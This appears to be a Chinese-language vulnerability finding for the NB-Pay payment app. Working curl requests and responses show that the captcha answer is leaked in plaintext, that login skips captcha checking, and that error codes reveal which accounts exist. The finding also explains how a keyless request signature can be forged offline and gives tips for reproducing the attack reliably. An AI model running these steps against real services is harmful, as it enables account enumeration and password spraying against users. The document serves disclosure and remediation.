# NB-Pay /new-pay-app 登录图形验证码失效 + 账号枚举 oracle

## 前提
- `8890/tcp` 公网可达，context path `/new-pay-app`
- 零账号、零 Cookie、零 Token
- 有系统代理的环境必须 `curl --noproxy '*'` / `requests trust_env=False`
- 固定一个 `androidId` 即可（下文用 `artx15156dev`）

## 步骤 1：验证码接口明文回传答案

```bash
curl -s --noproxy '*' -H 'Content-Type: application/json' \
  -d '{"androidId":"artx15156dev"}' \
  http://<IP>:8890/new-pay-app/api/base/v1/generate-verification-code
```

响应：

```json
{"code":200,"msg":"success","data":{"code":"LOmU","base64Image":"iVBORw0KGgo..."}}
```

`data.code` 就是图形验证码答案，不需要 OCR。

## 步骤 2：登录端不校验验证码值

```bash
curl -s --noproxy '*' -H 'Content-Type: application/json' \
  -d '{"loginAccount":"abc123xyz","loginPassword":"Aa12345","verificationCode":"0000"}' \
  http://<IP>:8890/new-pay-app/api/login/v1/login
```

```json
{"code":4012,"msg":"当前账号未注册！","data":null}
```

把 `verificationCode` 换成 `9999` 重放，响应逐字一致 → 错误验证码没有被拦截，请求直接进入账号存在性判断。

## 步骤 3：只做非空校验

```bash
curl -s --noproxy '*' -H 'Content-Type: application/json' -d '{}' \
  http://<IP>:8890/new-pay-app/api/login/v1/login
```

```json
{"code":2002,"msg":"验证码不能为空 , 用户账号不能为空 , 用户登录密码不能为空","data":null}
```

## 步骤 4：必做对照组——注册接口确实校验

```
POST /new-pay-app/api/login/v1/register
{"...": "...", "verificationCode":"0000", "androidId":"artx15156dev"}
```

```json
{"code":4005,"msg":"验证码错误！","data":null}
```

用 `devAAA` 拿到的 code 配 `devBBB` 的 androidId 提交同样 4005（注册端还绑设备）。
登录放行 + 注册拦截，才排除了「服务器整体关掉验证码」这一解释。

## 步骤 5：利用方式

- `4012` → 账号不存在
- 非 `4012`（进入口令比对）→ 账号存在
- 本实例 25 个派生账号连续约 35 次登录全部 4012，无 429 / 无锁定 / 无验证码升级
  → 可无限枚举账号 + 在线口令喷洒；配合步骤 1 的明文 code 也可程序化通过任何仍校验 code 的旁路接口

## 附：/rout 签名信封可离线伪造（同 finding 证据）

- 过滤器只对 `URI == /new-pay-app/rout` 生效；`/new-pay-app/api/...` 直接可达，不经过信封。
- `DecryptParamUtil.checkSign`：`sign = notice(16B) + SHA256(timestamp+uuid+token+version+notice)`，哈希不含任何密钥 → 任何人都能离线构造合法信封。
- 判据三连：
  1. 伪造信封 POST `/new-pay-app/rout` → HTTP 200，body 用本地 encryptKey 可解出业务 JSON（与直连逐字一致）
  2. 篡改 `sign` → HTTP 500 `{"status":500,"message":"验签失败，非法的签名！"}`
  3. 篡改 header 密文 → HTTP 500 `{"status":500,"message":"数据解密异常！"}`
- 注意：业务方法仍有 JWT + Redis 双校验，本项只证明签名门可伪造/可绕过，不等于取得用户会话。

## 常见失败原因
- 走了代理：出现假 200 / 502，先 `--noproxy '*'` 复测
- context path 漏写 `/new-pay-app`，或打到 443 / 8892（那是另一套后台）
- 路由名靠猜：先从 `8890/new-pay-app/v3/api-docs` 取真实 path
- 判定看 HTTP 200 而不是响应体 `code` / `msg` 差异